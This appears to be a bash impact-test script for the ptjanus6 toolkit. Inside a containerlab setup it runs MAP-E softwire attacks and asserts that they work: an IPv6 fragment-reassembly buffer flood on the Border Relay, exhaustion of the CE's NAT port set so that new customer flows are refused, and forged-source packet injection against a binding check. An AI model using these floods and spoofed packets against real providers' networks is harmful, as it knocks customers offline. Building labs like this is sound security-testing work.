#!/usr/bin/env bash
# ptjanus6 MAP-E / MAP-T IMPACT tests (RFC 7597/7599 softwire on plain Linux - no MAP BR).
#
# For each mape module: snapshot the live br/ce kernel state, fire the attack from the
# attacker node, re-snapshot, and assert the documented success signal actually happened on
# a REAL softwire datapath built from stock Linux parts (ip6tnl ipip6 decap + IPv6 reassembly
# + NAPT44 via iptables MASQUERADE + an iptables u32 binding check). This proves effect on a
# live datapath - not just that the packet is well-formed. Honest approximations are called out
# in-line and in mape.clab.yml.
#
# Usage (after `sudo clab deploy -t mape.clab.yml`):  sudo bash impact.sh
# Runtime ~2-3 min: scapy sends each frame on its own socket, so the exhaust / frag floods
# (hundreds of frames) dominate the wall time; the frag aging phase adds a short fixed wait.
set -uo pipefail

LAB=ptjanus6-mape
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

# ---- MAP addressing / emulated BMR (mirrors mape.clab.yml) --------------------------------
BR_V6=2001:db8:a::1          # MAP Border Relay (outer dst for br-frag / port-inject)
CE_NODE_V6=2001:db8:a::2     # MAP CE node = restricted-range NAPT44 (outer dst for ce-exhaust)
CE_SRC_V6=2001:db8:ce00::1     # forged CE MAP source (outer src; both ip6tnl heads key on it)
INNER_SRC=198.51.100.5         # CE shared public IPv4 (the rule's IPv4 = inner src)
SERVER_V4=203.0.113.1          # IPv4 server past the BR v4 uplink (port-inject emergence)
RESOLVER_V4=198.18.0.1         # IPv4 resolver past the CE v4 uplink (ce-exhaust emergence)
CE_CGN_V4=198.18.0.254         # CE's NAPT44 public uplink address
# Emulated BMR: a=6, k=8 => M=2, port set = (2^6-1)*2^2 = 252 ports; demo PSID = 5.
PSID=5; PSID_LEN=8; PSID_OFFSET=6
PORTSET=252                    # (2^a - 1)*2^M ; also the CE MASQUERADE range width (30000-30251)

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

# bounded tcpdump capture: $1 node $2 iface $3 bpf $4 outfile $5 seconds
cap_start(){ local n=$1 ifc=$2 bpf=$3 out=$4 secs=$5
             onsh "$n" "rm -f $out"; onbg "$n" sh -c "timeout $secs tcpdump -ln -i $ifc '$bpf' > $out 2>&1"; }

# NOTE (same idiom as the dslite lab): `grep -c` prints the count but EXITS 1 when 0, so we
# pipe through `head -1` (always exit 0, one line) and default an empty result via ${VAR:-0}.
snmp6(){ onsh br "grep -E '^$1' /proc/net/snmp6 | awk '{print \$2}' | head -1"; }   # $1 counter name
ct_dns(){ onsh ce "conntrack -L 2>/dev/null | grep -c 'dport=53' | head -1"; }

BR_MAC=$(on br cat /sys/class/net/eth1/address | tr -d '\r')
CE_MAC=$(on ce cat /sys/class/net/eth1/address | tr -d '\r')

echo "== facts =="
echo "  BR ${BR_V6} (mac ${BR_MAC})   CE-node ${CE_NODE_V6} (mac ${CE_MAC})"
echo "  forged CE MAP source ${CE_SRC_V6}  inner-src(shared IPv4) ${INNER_SRC}"
echo "  server ${SERVER_V4} (past BR uplink)   resolver ${RESOLVER_V4} (past CE NAPT ${CE_CGN_V4})"
echo "  emulated BMR: a=${PSID_OFFSET} k=${PSID_LEN} => M=$((16-PSID_OFFSET-PSID_LEN)); port set=${PORTSET}; PSID=${PSID}"
echo "  BR softwire decap + CE NAPT44 range:"
on br ip -6 tunnel show br0 2>/dev/null | sed 's/^/    br: /'
on ce ip -6 tunnel show ce0 2>/dev/null | sed 's/^/    ce: /'
onsh ce "iptables -t nat -S POSTROUTING | grep MASQUERADE | sed 's/^/    ce: /'"

# ---------------------------------------------------------------- 0. baseline (softwires live)
# Prove BOTH softwire heads work before attacking, so every attack delta is a clean signal.
echo "== baseline: both softwire heads decapsulate a legit MAP-E flow =="
onsh ce "conntrack -F 2>/dev/null"
# (a) BR decap+forward: one in-rule MAP-E TCP SYN must emerge at the server (no binding rule yet).
cap_start internet eth1 "tcp and port 80 and host ${INNER_SRC}" /tmp/base-br.cap 6
sleep 1
on attacker $PT mape port-inject -i eth1 --attack --i-am-authorized --target "$BR_V6" \
   --br "$BR_V6" --ce "$CE_SRC_V6" --inner-src "$INNER_SRC" --inner-dst "$SERVER_V4" \
   --psid "$PSID" --psid-len "$PSID_LEN" --psid-offset "$PSID_OFFSET" --dport 80 \
   --br-mac "$BR_MAC" -c 2 >/tmp/base-br.log 2>&1
sleep 1.5
BASE_BR=$(onsh internet "grep -c '${INNER_SRC}.1044 > ${SERVER_V4}.80: Flags \\[S\\]' /tmp/base-br.cap 2>/dev/null | head -1")
# (b) CE decap+NAPT: one MAP-E DNS flow must emerge at the resolver from the CE's NAPT address.
cap_start internet eth2 "udp and port 53 and src ${CE_CGN_V4}" /tmp/base-ce.cap 6
sleep 1
on attacker $PT mape ce-exhaust -i eth1 --attack --i-am-authorized --target "$CE_NODE_V6" \
   --br "$CE_NODE_V6" --ce "$CE_SRC_V6" --inner-src "$INNER_SRC" --resolver "$RESOLVER_V4" \
   --psid "$PSID" --psid-len "$PSID_LEN" --psid-offset "$PSID_OFFSET" --num 1 \
   --br-mac "$CE_MAC" -c 1 >/tmp/base-ce.log 2>&1
sleep 1.5
BASE_CE=$(onsh internet "grep -c '${CE_CGN_V4}.* > ${RESOLVER_V4}.53' /tmp/base-ce.cap 2>/dev/null | head -1")
echo "  BR path: server saw ${BASE_BR:-0} in-rule SYN(s) (src ${INNER_SRC}:1044)"
echo "  CE path: resolver saw ${BASE_CE:-0} NAPT'd DNS flow(s) (src ${CE_CGN_V4})"
if [ "${BASE_BR:-0}" -ge 1 ]; then
  ok "BR softwire head live: in-rule MAP-E packet decapsulated + forwarded to the server"
else no "BR decap path dead - fix the lab before trusting attack deltas"; fi
if [ "${BASE_CE:-0}" -ge 1 ]; then
  ok "CE softwire head live: MAP-E DNS flow decapsulated + NAPT44'd to the resolver"
else no "CE decap/NAPT path dead - fix the lab before trusting attack deltas"; fi
onsh ce "conntrack -F 2>/dev/null"

# ---------------------------------------------------------------- 1. mape-br-frag (6.4)  STRONG
# Flood the BR with incomplete first fragments (offset 0, M=1, nh=4) of MAP-E datagrams. Each
# enters the BR's OWN IPv6 reassembly path (dst = the BR) and ties up a buffer it would need to
# read the inner port that selects a CE (RFC 7597 8.3.2). None ever completes.
echo "== mape-br-frag (flood incomplete first fragments -> BR reassembly buffers) =="
NUM_FRAG=600
# A SHORT reassembly timeout, set BEFORE the flood, so every half-open datagram ages out within
# the run. (Linux does not reschedule the timers of already-queued datagrams, so the short value
# must precede the flood - lowering it afterwards leaves the in-flight queues on their original
# timer.) Peak *simultaneous* occupancy is then bounded by send-rate x timeout and the kernel
# exposes no live-occupancy counter, so we measure the cumulative, rigorous signals instead:
# Ip6ReasmReqds = reassembly contexts the BR was forced to allocate; Ip6ReasmTimeout/Fails =
# every one never completed and aged out. A real BR's default 60 s window holds far more at once.
on br sysctl -w net.ipv6.ip6frag_time=4 >/dev/null 2>&1
R_REQDS0=$(snmp6 Ip6ReasmReqds); R_FAIL0=$(snmp6 Ip6ReasmFails); R_TMO0=$(snmp6 Ip6ReasmTimeout)
echo "  BR Ip6ReasmReqds BEFORE: ${R_REQDS0:-0}  (Fails ${R_FAIL0:-0}, Timeout ${R_TMO0:-0})"
on attacker $PT mape br-frag -i eth1 --attack --i-am-authorized --target "$BR_V6" \
   --br "$BR_V6" --ce "$CE_SRC_V6" --inner-src "$INNER_SRC" --inner-dst "$SERVER_V4" \
   --num "$NUM_FRAG" --size 1280 --br-mac "$BR_MAC" -c 1 >/tmp/frag.log 2>&1
R_REQDS1=$(snmp6 Ip6ReasmReqds)
D_REQDS=$(( ${R_REQDS1:-0} - ${R_REQDS0:-0} ))
echo "  BR Ip6ReasmReqds AFTER : ${R_REQDS1:-0}   (delta ${D_REQDS}; sent ${NUM_FRAG} incomplete datagrams)"
if [ "$D_REQDS" -ge $(( NUM_FRAG * 8 / 10 )) ]; then
  ok "BR IPv6 reassembly engaged: Ip6ReasmReqds climbed by ${D_REQDS} (~${NUM_FRAG} half-open buffers allocated)"
else no "BR reassembly counters did not climb as expected (delta=${D_REQDS})"; fi
# Aging phase: the half-open datagrams can only be freed by timeout (they never complete); wait
# past ip6frag_time and watch Ip6ReasmTimeout / Ip6ReasmFails climb by ~num.
echo "  -- aging phase: wait past ip6frag_time(4s) so the half-open datagrams time out --"
sleep 8
R_FAIL1=$(snmp6 Ip6ReasmFails); R_TMO1=$(snmp6 Ip6ReasmTimeout)
D_FAIL=$(( ${R_FAIL1:-0} - ${R_FAIL0:-0} )); D_TMO=$(( ${R_TMO1:-0} - ${R_TMO0:-0} ))
echo "  BR Ip6ReasmTimeout delta ${D_TMO} ; Ip6ReasmFails delta ${D_FAIL}"
onsh br "grep -E 'Ip6ReasmReqds|Ip6ReasmFails|Ip6ReasmTimeout' /proc/net/snmp6 | sed 's/^/    /'"
if [ "$D_TMO" -ge $(( NUM_FRAG * 7 / 10 )) ] && [ "$D_FAIL" -ge $(( NUM_FRAG * 7 / 10 )) ]; then
  ok "half-open datagrams aged out: Ip6ReasmTimeout +${D_TMO}, Ip6ReasmFails +${D_FAIL} (reassembly-buffer DoS)"
else no "timeout/fail counters did not climb as expected (timeout+${D_TMO}, fails+${D_FAIL})"; fi
# --collide note (characterisation, no PASS/FAIL): ONE reused fragment ID (RFC 7597 8.3.1/8.3.3
# ID-collision case). On this overlap-strict kernel (RFC 8200) each reused first fragment OVERLAPS
# the queued one, so the BR tears the reassembly queue down and rebuilds it per packet.
C_REQDS0=$(snmp6 Ip6ReasmReqds); C_FAIL0=$(snmp6 Ip6ReasmFails)
on attacker $PT mape br-frag -i eth1 --attack --i-am-authorized --target "$BR_V6" \
   --br "$BR_V6" --ce "$CE_SRC_V6" --inner-src "$INNER_SRC" --inner-dst "$SERVER_V4" \
   --num 100 --size 1280 --collide --br-mac "$BR_MAC" -c 1 >/tmp/frag-collide.log 2>&1
sleep 1
C_REQDS1=$(snmp6 Ip6ReasmReqds); C_FAIL1=$(snmp6 Ip6ReasmFails)
echo "  --collide (100 frames, ONE reused ID): Ip6ReasmReqds +$(( ${C_REQDS1:-0} - ${C_REQDS0:-0} )), Ip6ReasmFails +$(( ${C_FAIL1:-0} - ${C_FAIL0:-0} ))"
echo "    -> reused-ID first fragments overlap, so the BR rebuilds the queue per packet (churn, not"
echo "       sustained occupancy). Distinct IDs (default) are the buffer-occupancy vector; ID"
echo "       collisions are the cross-CE mis-association/corruption vector, not a single-sender DoS."
sleep 5   # let the collide churn settle before the next test

# ---------------------------------------------------------------- 2. mape-ce-exhaust (6.3)
# Flood the CE with distinct in-rule PSID flows. The CE decapsulates each and NAPT44s it out a
# 252-port MASQUERADE range (the emulated PSID port set). Each distinct in-rule source port
# claims one binding; the table fills to the range size and a fresh flow then gets none.
echo "== mape-ce-exhaust (fill the CE's restricted PSID port set -> no new bindings) =="
onsh ce "conntrack -F 2>/dev/null"
CT0=$(ct_dns)
echo "  CE NAPT DNS bindings BEFORE: ${CT0:-0}  (MASQUERADE range 30000-30251 = ${PORTSET} ports)"
on attacker $PT mape ce-exhaust -i eth1 --attack --i-am-authorized --target "$CE_NODE_V6" \
   --br "$CE_NODE_V6" --ce "$CE_SRC_V6" --inner-src "$INNER_SRC" --resolver "$RESOLVER_V4" \
   --psid "$PSID" --psid-len "$PSID_LEN" --psid-offset "$PSID_OFFSET" --num 2048 \
   --br-mac "$CE_MAC" -c 1 >/tmp/exhaust.log 2>&1
sleep 1
CT1=$(ct_dns)
echo "  CE NAPT DNS bindings AFTER : ${CT1:-0}  (attack --num 2048 is capped to the ${PORTSET}-port set)"
onsh ce "conntrack -L 2>/dev/null | grep 'dport=53' | head -2 | sed 's/^/    ct: /'"
if [ "${CT1:-0}" -ge $(( PORTSET * 9 / 10 )) ]; then
  ok "CE NAPT state filled to the PSID port set: ${CT0:-0}->${CT1:-0} bindings (~${PORTSET}, range saturated)"
else no "CE NAPT state did not fill as expected (${CT0:-0}->${CT1:-0}, wanted ~${PORTSET})"; fi
# Control: an ALREADY-bound in-rule flow (port 1044) still passes - proves the path is alive.
cap_start internet eth2 "udp and port 53 and src ${CE_CGN_V4}" /tmp/ctl.cap 6
sleep 1
on attacker $PT mape ce-exhaust -i eth1 --attack --i-am-authorized --target "$CE_NODE_V6" \
   --br "$CE_NODE_V6" --ce "$CE_SRC_V6" --inner-src "$INNER_SRC" --resolver "$RESOLVER_V4" \
   --psid "$PSID" --psid-len "$PSID_LEN" --psid-offset "$PSID_OFFSET" --num 1 \
   --br-mac "$CE_MAC" -c 1 >/dev/null 2>&1
sleep 1.5
CTL_SEEN=$(onsh internet "grep -c '${CE_CGN_V4}.* > ${RESOLVER_V4}.53' /tmp/ctl.cap 2>/dev/null | head -1")
# Fresh customer flows: a BURST of NEW bindings (distinct PSID-6 ports, none yet seen). With the
# 252-port range saturated, the NAPT can admit at most its residual free slots (best-effort UDP
# loss leaves a flow or two short of 252), so the overwhelming majority are refused - the real
# customer-facing effect: once the port set is full, new connections stop opening.
FRESH_N=20
cap_start internet eth2 "udp and port 53 and src ${CE_CGN_V4}" /tmp/fresh.cap 8
sleep 1
on attacker $PT mape ce-exhaust -i eth1 --attack --i-am-authorized --target "$CE_NODE_V6" \
   --br "$CE_NODE_V6" --ce "$CE_SRC_V6" --inner-src "$INNER_SRC" --resolver "$RESOLVER_V4" \
   --psid 6 --psid-len "$PSID_LEN" --psid-offset "$PSID_OFFSET" --num "$FRESH_N" \
   --br-mac "$CE_MAC" -c 1 >/dev/null 2>&1
sleep 2
FRESH_SEEN=$(onsh internet "grep -c '${CE_CGN_V4}.* > ${RESOLVER_V4}.53' /tmp/fresh.cap 2>/dev/null | head -1")
FRESH_REF=$(( FRESH_N - ${FRESH_SEEN:-0} ))
CT2=$(ct_dns)
echo "  control (already-bound port 1044) still emerged at resolver: ${CTL_SEEN:-0}"
echo "  FRESH burst: ${FRESH_N} new customer flows attempted, ${FRESH_SEEN:-0} got a binding, ${FRESH_REF} REFUSED (bindings now ${CT2:-0})"
if [ "${CTL_SEEN:-0}" -ge 1 ] && [ "${FRESH_REF}" -ge $(( FRESH_N * 7 / 10 )) ]; then
  ok "port set exhausted: established flows still pass, but ${FRESH_REF}/${FRESH_N} fresh customer flows get NO binding"
else no "exhaustion signal unclear (control=${CTL_SEEN:-0}, fresh refused=${FRESH_REF}/${FRESH_N})"; fi

# ---------------------------------------------------------------- 3. mape-port-inject (6.1)
# REAL BR source<->PSID binding check (RFC 7597 Sec 8.1). A conformant BR binds the IPv4+PSID
# carried in the outer IPv6 source (RFC 7597 Sec 5.2 CE IID |0:16|IPv4:32|PSID:16|) to the PSID
# the inner transport source port actually falls in (App. B), and forwards only when they AGREE.
# We run exactly that check as a standalone PYTHON validator (br_binding_check.py) on the BR,
# over a pcap taken on the BR's INGRESS interface PRE-decap - where the outer IPv6 source AND the
# inner IPv4/TCP are both present in one frame. The validator recomputes BOTH PSIDs FROM FIRST
# PRINCIPLES and does NOT import ptjanus6, so the check is independent of the attack code.
#
# (This replaces the old iptables u32 "binding check", which only read the DECAPSULATED inner
#  TCP source port's PSID byte ((sport>>2)&0xFF) and NEVER inspected the IPv6 source - so it was
#  not a source<->PSID binding at all, and its DROP was asserted only by the packet's absence at
#  the server, not by counting a real drop. Here the forged source is the upgraded plugin's
#  EA-encoded source (it carries PSID 5), and the drop is COUNTED: out-of-rule DROP == packets
#  sent, not merely "none accepted".)
echo "== mape-port-inject (REAL BR source<->PSID binding check: in-rule ACCEPT vs out-of-rule DROP) =="
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
docker cp "${SCRIPT_DIR}/br_binding_check.py" "${P}-br:/tmp/br_binding_check.py" >/dev/null 2>&1
# The EA-encoded source the upgraded plugin forges (its IID encodes inner-src IPv4 + PSID). Used
# only to SCOPE the capture; the validator still derives src_psid from the captured bytes itself.
CE_EA=$(on attacker python3 -c "from ptjanus6.core import wire; print(wire.map_ce_address('2001:db8:ce00::/40','${INNER_SRC}',${PSID}))" | tr -d '\r')
CE_DEC=$(on attacker python3 -c "from ptjanus6.core import wire; print(wire.map_decode_ce('${CE_EA}'))" | tr -d '\r')
echo "  forged CE source (EA-encoded, carries PSID ${PSID}): ${CE_EA}   [BR decodes IID -> ${CE_DEC}]"
NUM_INJECT=10

# Capture MAP-E frames on the BR ingress (pre-decap, -U so each frame is flushed), fire N copies,
# then wait for the bounded capture to close+flush before the validator parses the pcap.
inject_case(){ local flag=$1 out=$2
  onsh br "rm -f $out"
  onbg br sh -c "timeout 5 tcpdump -ln -U -w $out -i eth1 'ip6 proto 4 and src ${CE_EA}' >/dev/null 2>&1"
  sleep 1
  on attacker $PT mape port-inject -i eth1 --attack --i-am-authorized --target "$BR_V6" \
     --br "$BR_V6" --inner-src "$INNER_SRC" --inner-dst "$SERVER_V4" \
     --psid "$PSID" --psid-len "$PSID_LEN" --psid-offset "$PSID_OFFSET" $flag --proto tcp-syn --dport 80 \
     --br-mac "$BR_MAC" -c "$NUM_INJECT" >/dev/null 2>&1
  sleep 5
}

# (a) in-rule forgery: EA source carries PSID 5 AND the inner port is in PSID 5's set -> AGREE -> ACCEPT all N.
inject_case "" /tmp/pi-in.pcap
IN_OUT=$(on br python3 /tmp/br_binding_check.py /tmp/pi-in.pcap "$PSID_OFFSET" "$PSID_LEN")
echo "$IN_OUT" | sed 's/^/    in : /'
IN_ACC=$(echo "$IN_OUT"  | grep -oE 'ACCEPT=[0-9]+' | cut -d= -f2)
IN_DROP=$(echo "$IN_OUT" | grep -oE 'DROP=[0-9]+'   | cut -d= -f2)
IN_TOT=$(echo "$IN_OUT"  | grep -oE 'TOTAL=[0-9]+'  | cut -d= -f2)
# (b) out-of-rule forgery: SAME PSID-5 source, but the inner port is in a DIFFERENT PSID's set -> DISAGREE -> DROP all N.
inject_case "--out-of-rule" /tmp/pi-out.pcap
OUT_OUT=$(on br python3 /tmp/br_binding_check.py /tmp/pi-out.pcap "$PSID_OFFSET" "$PSID_LEN")
echo "$OUT_OUT" | sed 's/^/    out: /'
OUT_ACC=$(echo "$OUT_OUT"  | grep -oE 'ACCEPT=[0-9]+' | cut -d= -f2)
OUT_DROP=$(echo "$OUT_OUT" | grep -oE 'DROP=[0-9]+'   | cut -d= -f2)
OUT_TOT=$(echo "$OUT_OUT"  | grep -oE 'TOTAL=[0-9]+'  | cut -d= -f2)

echo "  in-rule  : validator ACCEPT=${IN_ACC:-0} DROP=${IN_DROP:-0} of TOTAL=${IN_TOT:-0} captured (sent ${NUM_INJECT})"
echo "  out-rule : validator ACCEPT=${OUT_ACC:-0} DROP=${OUT_DROP:-0} of TOTAL=${OUT_TOT:-0} captured (sent ${NUM_INJECT})"
if [ "${IN_TOT:-0}" -eq "$NUM_INJECT" ] && [ "${IN_ACC:-0}" -eq "$NUM_INJECT" ] && [ "${IN_DROP:-0}" -eq 0 ]; then
  ok "in-rule forgery ACCEPTED by the BR binding check: all ${NUM_INJECT} have source-PSID == inner-port-PSID (RFC 7597 Sec 8.1)"
else no "in-rule binding check did not ACCEPT all N (accept=${IN_ACC:-0}, drop=${IN_DROP:-0}, captured=${IN_TOT:-0}, sent ${NUM_INJECT})"; fi
if [ "${OUT_TOT:-0}" -eq "$NUM_INJECT" ] && [ "${OUT_DROP:-0}" -eq "$NUM_INJECT" ] && [ "${OUT_ACC:-0}" -eq 0 ]; then
  ok "out-of-rule forgery DROPPED by the BR binding check: DROP count ${OUT_DROP:-0} == packets sent ${NUM_INJECT} (source-PSID != inner-port-PSID)"
else no "out-of-rule binding check did not DROP all N (drop=${OUT_DROP:-0}, accept=${OUT_ACC:-0}, captured=${OUT_TOT:-0}, sent ${NUM_INJECT})"; fi

echo ""
echo "==================== MAP-E IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
